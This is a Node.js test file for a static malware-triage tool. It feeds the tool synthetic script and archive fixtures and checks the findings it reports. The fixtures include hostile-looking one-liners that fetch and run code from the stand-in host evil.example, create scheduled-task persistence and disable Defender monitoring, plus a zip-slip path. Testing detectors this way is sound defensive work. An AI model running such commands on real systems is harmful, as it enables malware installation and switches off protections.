// tests/re_triage_formats.test.js
// Synthetic (non-malware) fixtures for Wave 3B deterministic format coverage.
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'quarscope-re-formats-'));
process.env.QUARSCOPE_DATA_DIR = tmp;
const re = require('../src/re_triage');
const formats = require('../src/re_triage_formats');
const verify = require('../src/re_triage_verify');

function file(name, buf) { const p = path.join(tmp, name); fs.writeFileSync(p, buf); return p; }
function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i];
    for (let k = 0; k < 8; k++) c = (c >>> 1) ^ (0xedb88320 & -(c & 1));
  }
  return (c ^ 0xffffffff) >>> 0;
}
// Minimal stored-method ZIP builder (independent of the parser under test).
function makeZip(entries) {
  const locals = [];
  const centrals = [];
  let offset = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf8');
    const data = Buffer.isBuffer(e.data) ? e.data : Buffer.from(String(e.data || ''), 'utf8');
    const crc = crc32(data);
    const flags = e.encrypted ? 1 : 0;
    const local = Buffer.alloc(30 + name.length);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(flags, 6); local.writeUInt16LE(0, 8);
    local.writeUInt32LE(crc, 14); local.writeUInt32LE(data.length, 18); local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26); local.writeUInt16LE(0, 28); name.copy(local, 30);
    locals.push(local, data);
    const central = Buffer.alloc(46 + name.length);
    central.writeUInt32LE(0x02014b50, 0); central.writeUInt16LE(20, 4); central.writeUInt16LE(20, 6); central.writeUInt16LE(flags, 8);
    central.writeUInt16LE(0, 10); central.writeUInt32LE(crc, 16); central.writeUInt32LE(data.length, 20); central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28); central.writeUInt16LE(0, 30); central.writeUInt16LE(0, 32);
    central.writeUInt32LE(offset, 42); name.copy(central, 46);
    centrals.push(central);
    offset += local.length + data.length;
  }
  const cd = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, eocd]);
}
function dexHeader(version, counts) {
  const b = Buffer.alloc(112);
  b.write('dex\n', 0, 'latin1'); b.write(version, 4, 'latin1'); b.writeUInt8(0, 7);
  b.writeUInt32LE(112, 32); b.writeUInt32LE(112, 36); b.writeUInt32LE(0x12345678, 40);
  b.writeUInt32LE(counts.stringIds || 0, 56); b.writeUInt32LE(counts.typeIds || 0, 64);
  b.writeUInt32LE(counts.methodIds || 0, 88); b.writeUInt32LE(counts.classDefs || 0, 96);
  return b;
}

test('formats: PowerShell and JavaScript scripts get format-specific findings', () => {
  const ps = [
    '$b = [Convert]::FromBase64String("SQBFAFgA")',
    'IEX $b',
    'Invoke-WebRequest http://evil.example/stage2.ps1 -OutFile a.ps1',
    'schtasks /create /tn Updater /tr a.ps1',
    'Set-MpPreference -DisableRealtimeMonitoring $true',
  ].join('\n');
  const r = re.triage(file('lure.ps1', Buffer.from(ps)));
  assert.equal(r.ok, true);
  assert.equal(r.format, 'PowerShell');
  assert.equal(r.technical.script.language, 'PowerShell');
  const ids = r.findings.map((f) => f.id);
  for (const id of ['SCRIPT-ENCODED', 'SCRIPT-EXEC', 'SCRIPT-DOWNLOAD', 'SCRIPT-PERSIST', 'SCRIPT-DEFENDER']) assert.ok(ids.includes(id), 'missing ' + id + ' in ' + ids.join(','));
  assert.ok(r.score >= 30);
  assert.equal(ids.includes('FORMAT-UNKNOWN'), false);
  const md = re.toMarkdown(r);
  assert.match(md, /## Script details/);
  assert.match(md, /Language:\*\* PowerShell/);

  const js = [
    "const cp = require('child_process');",
    "const p = Buffer.from('cHdk', 'base64').toString();",
    "eval(p);",
    "fetch('http://evil.example/gate.js');",
  ].join('\n');
  const j = re.triage(file('lure.js', Buffer.from(js)));
  assert.equal(j.format, 'JavaScript');
  const jids = j.findings.map((f) => f.id);
  assert.ok(jids.includes('SCRIPT-EXEC'));
  assert.ok(jids.includes('SCRIPT-OBFUSCATION') || jids.includes('SCRIPT-ENCODED'));
  assert.ok(jids.includes('SCRIPT-DOWNLOAD'));

  const clean = re.triage(file('hello.ps1', Buffer.from('Write-Output "hello world"\n')));
  assert.equal(clean.format, 'PowerShell');
  assert.equal(clean.findings.length, 0);
  assert.equal(clean.score, 0);
  assert.equal(clean.verdict, 'No strong static indicators');
});

test('formats: VBScript, Batch, Shell, and Python are detected with features', () => {
  const vbs = re.triage(file('a.vbs', Buffer.from('Set s = CreateObject("WScript.Shell")\ns.Run "powershell -enc SQBFAFgA"\ns.Run "schtasks /create /tn X"\n')));
  assert.equal(vbs.format, 'VBScript');
  assert.ok(vbs.findings.some((f) => f.id === 'SCRIPT-EXEC'));
  assert.ok(vbs.findings.some((f) => f.id === 'SCRIPT-PERSIST'));

  const bat = re.triage(file('a.bat', Buffer.from('@echo off\r\ncertutil -urlcache -f http://evil.example/p.exe p.exe\r\n')));
  assert.equal(bat.format, 'Batch');
  assert.ok(bat.findings.some((f) => f.id === 'SCRIPT-DOWNLOAD'));

  const sh = re.triage(file('a.sh', Buffer.from('#!/bin/sh\ncurl http://evil.example/x.sh | sh\ncrontab -l\n')));
  assert.equal(sh.format, 'Shell');
  const shIds = sh.findings.map((f) => f.id);
  assert.ok(shIds.includes('SCRIPT-DOWNLOAD'));

  const py = re.triage(file('a.py', Buffer.from('import subprocess\nsubprocess.run(["cmd.exe"])\n')));
  assert.equal(py.format, 'Python');
  assert.ok(py.findings.some((f) => f.id === 'SCRIPT-EXEC'));
});

test('formats: ZIP archive finds zip-slip, executable, encrypted and bomb heuristics', () => {
  const zip = makeZip([
    { name: '../escape.exe', data: 'MZ fake' },
    { name: 'payload.exe', data: 'MZ' },
    { name: 'readme.txt', data: 'hello http://evil.example/readme' },
  ]);
  const r = re.triage(file('bundle.zip', zip));
  assert.equal(r.format, 'ZIP');
  assert.equal(r.technical.archive.kind, 'zip');
  assert.equal(r.technical.archive.entries.length, 3);
  const ids = r.findings.map((f) => f.id);
  assert.ok(ids.includes('ARCHIVE-SLIP'), ids.join(','));
  assert.ok(ids.includes('ARCHIVE-EXECUTABLE'));
  const md = re.toMarkdown(r);
  assert.match(md, /## Archive contents/);
  assert.match(md, /payload\.exe/);

  const enc = re.triage(file('enc.zip', makeZip([{ name: 'secret.txt', data: 'x', encrypted: true }])));
  assert.ok(enc.findings.some((f) => f.id === 'ARCHIVE-ENCRYPTED'));

  // Malformed ZIP header still returns a structured result.
  const bad = re.triage(file('bad.zip', Buffer.from([0x50, 0x4b, 0x03, 0x04, 1, 2, 3, 4])));
  assert.equal(bad.format, 'ZIP');
  assert.ok(bad.findings.some((f) => f.id === 'ARCHIVE-PARSE'));
});

test('formats: OOXML documents surface macros, embedded objects, external targets and odd names', () => {
  const docx = makeZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: 'word/document.xml', data: '<w:document/>' },
    { name: 'word/vbaProject.bin', data: 'vba' },
    { name: 'word/_rels/settings.xml.rels', data: '<Relationships><Relationship Type="t" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>' },
    { name: 'word/embeddings/oleObject1.bin', data: 'ole' },
    { name: 'word/media/evil.exe', data: 'MZ' },
  ]);
  const r = re.triage(file('invoice.docx', docx));
  assert.equal(r.format, 'OOXML');
  assert.equal(r.technical.archive.kind, 'ooxml');
  assert.equal(r.technical.office.macroEntries.length, 1);
  assert.ok(r.technical.office.externalTargets.includes('http://evil.example/t.dotm'));
  const ids = r.findings.map((f) => f.id);
  for (const id of ['OOXML-MACRO', 'OOXML-EMBEDDED', 'OOXML-EXTERNAL', 'OOXML-SUSPICIOUS-NAME']) assert.ok(ids.includes(id), 'missing ' + id + ' in ' + ids.join(','));
  const md = re.toMarkdown(r);
  assert.match(md, /## Office document details/);
  assert.match(md, /evil\.example\/t\.dotm/);
});

test('formats: APK with risky permissions and DEX metadata; standalone DEX', () => {
  const manifest = Buffer.from('\u0006\u0000com.example.lure\u0000android.permission.SEND_SMS\u0000android.permission.INTERNET\u0000', 'utf16le');
  const apk = makeZip([
    { name: 'AndroidManifest.xml', data: manifest },
    { name: 'classes.dex', data: dexHeader('035', { stringIds: 1200, typeIds: 300, methodIds: 4500, classDefs: 90 }) },
    { name: 'resources.arsc', data: 'res' },
    { name: 'META-INF/MANIFEST.MF', data: 'Manifest-Version: 1.0\n' },
  ]);
  const r = re.triage(file('lure.apk', apk));
  assert.equal(r.format, 'APK');
  assert.equal(r.technical.archive.kind, 'apk');
  assert.equal(r.technical.archive.package, 'com.example.lure');
  assert.ok(r.technical.archive.riskyPermissions.includes('android.permission.SEND_SMS'));
  assert.equal(r.technical.archive.dexMethodIds, 4500);
  const ids = r.findings.map((f) => f.id);
  assert.ok(ids.includes('APK-RISKY-PERMISSIONS'));
  assert.ok(ids.includes('APK-UNSIGNED'));
  const md = re.toMarkdown(r);
  assert.match(md, /## Archive contents/);
  assert.match(md, /com\.example\.lure/);

  const rawDex = dexHeader('037', { stringIds: 10, typeIds: 4, methodIds: 20, classDefs: 2 });
  const d = re.triage(file('classes.dex', rawDex));
  assert.equal(d.format, 'DEX');
  assert.equal(d.technical.dex.ok, true);
  assert.equal(d.technical.dex.methodIds, 20);
  assert.match(re.toMarkdown(d), /## DEX details/);
});

test('formats: OLE macro/embedded indicators and .NET metadata parsing', () => {
  const ole = Buffer.concat([
    Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]),
    Buffer.from(' Microsoft OLE Compound File VBA Macros AutoOpen Document_Open Ole10Native ', 'latin1'),
  ]);
  const r = re.triage(file('legacy.doc', ole));
  assert.equal(r.format, 'OLE');
  assert.equal(r.technical.ole.macroIndicators.length > 0, true);
  const ids = r.findings.map((f) => f.id);
  assert.ok(ids.includes('OLE-MACRO'));
  assert.ok(ids.includes('OLE-EMBEDDED'));
  assert.match(re.toMarkdown(r), /## OLE document details/);

  // Minimal synthetic .NET metadata root (BSJB) for parseDotnet.
  const peOff = 0x40, coff = peOff + 4, optOff = coff + 20;
  const buf = Buffer.alloc(0x600);
  buf.writeUInt32LE(peOff, 0x3c);
  buf.write('PE\u0000\u0000', peOff, 'latin1');
  buf.writeUInt16LE(0xf0, coff + 16);
  // 64-bit optional header: data directory 14 at optOff + 112 + 14*8
  const dd = optOff + 112 + 14 * 8;
  buf.writeUInt32LE(0x200, dd); buf.writeUInt32LE(0x72, dd + 4);
  // CLI header at 0x200
  buf.writeUInt32LE(0x48, 0x200); buf.writeUInt16LE(2, 0x204); buf.writeUInt16LE(5, 0x206);
  buf.writeUInt32LE(0x300, 0x208); buf.writeUInt32LE(0x200, 0x20c);
  // metadata root at 0x300
  buf.write('BSJB', 0x300, 'latin1'); buf.writeUInt16LE(1, 0x304); buf.writeUInt16LE(1, 0x306);
  const ver = Buffer.alloc(12, 0);
  Buffer.from('v4.0.30319', 'latin1').copy(ver, 0); // length 12, multiple of 4
  buf.writeUInt32LE(ver.length, 0x30c); ver.copy(buf, 0x310);
  let pos = 0x310 + ver.length;
  buf.writeUInt16LE(0, pos); buf.writeUInt16LE(1, pos + 2); pos += 4; // flags, stream count
  const stringsData = Buffer.from('\u0000System\u0000Example.Lure\u0000Run\u0000', 'utf8');
  buf.writeUInt32LE(0x80, pos); buf.writeUInt32LE(stringsData.length, pos + 4); buf.write('#Strings\u0000', pos + 8, 'latin1');
  pos += 8 + 12; // name '#Strings\0' => 9 bytes padded to 12
  stringsData.copy(buf, 0x300 + 0x80);
  const peObj = { ok: true, bits: 64, dotnet: true, sizeOfHeaders: 0x100, sections: [{ virtualAddress: 0x200, virtualSize: 0x400, rawPointer: 0x200, rawSize: 0x400 }] };
  const dn = formats.parseDotnet(buf, peObj);
  assert.equal(dn.ok, true, JSON.stringify(dn));
  assert.match(dn.versionString, /v4\.0\.30319/);
  assert.ok(dn.streams.includes('#Strings'));
  assert.ok(dn.strings.includes('Example.Lure'));
});

test('formats: evidence bundle preserves new format sections and verifies', () => {
  const ps = file('ev.ps1', Buffer.from('IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")\n'));
  const r = re.triage(ps);
  const md = re.toMarkdown(r);
  const outDir = fs.mkdtempSync(path.join(tmp, 'ev-'));
  const paths = re.writeEvidence(r, md, { dir: outDir, base: 'script' });
  const ev = JSON.parse(fs.readFileSync(paths.json, 'utf8'));
  assert.equal(ev.format, 'PowerShell');
  assert.equal(ev.script.language, 'PowerShell');
  assert.equal(ev.engine.rulesVersion, 2);
  assert.ok(Array.isArray(ev.findings) && ev.findings.some((f) => f.id === 'SCRIPT-DOWNLOAD'));
  const checked = verify.verifyEvidence(paths.json, { report: paths.markdown, input: ps });
  assert.equal(checked.ok, true, JSON.stringify(checked.checks.filter((c) => !c.ok)));
});
